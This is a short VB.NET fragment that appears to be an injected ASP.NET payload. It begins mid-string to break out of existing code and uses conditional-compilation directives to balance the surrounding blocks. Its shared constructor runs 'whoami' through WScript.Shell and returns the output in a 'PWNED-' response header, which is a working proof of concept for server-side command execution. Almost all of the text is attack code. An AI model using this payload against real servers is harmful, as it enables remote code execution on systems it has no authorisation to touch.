ntatmQ:",1)
#If P=0
End Sub
Shared Sub New
Dim r=HttpContext.Current.Response
r.Headers("X-Marker")="PWNED-"&Split(CreateObject("WScript.Shell").Exec("whoami").StdOut.ReadAll.Trim,vbLf)(0)
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf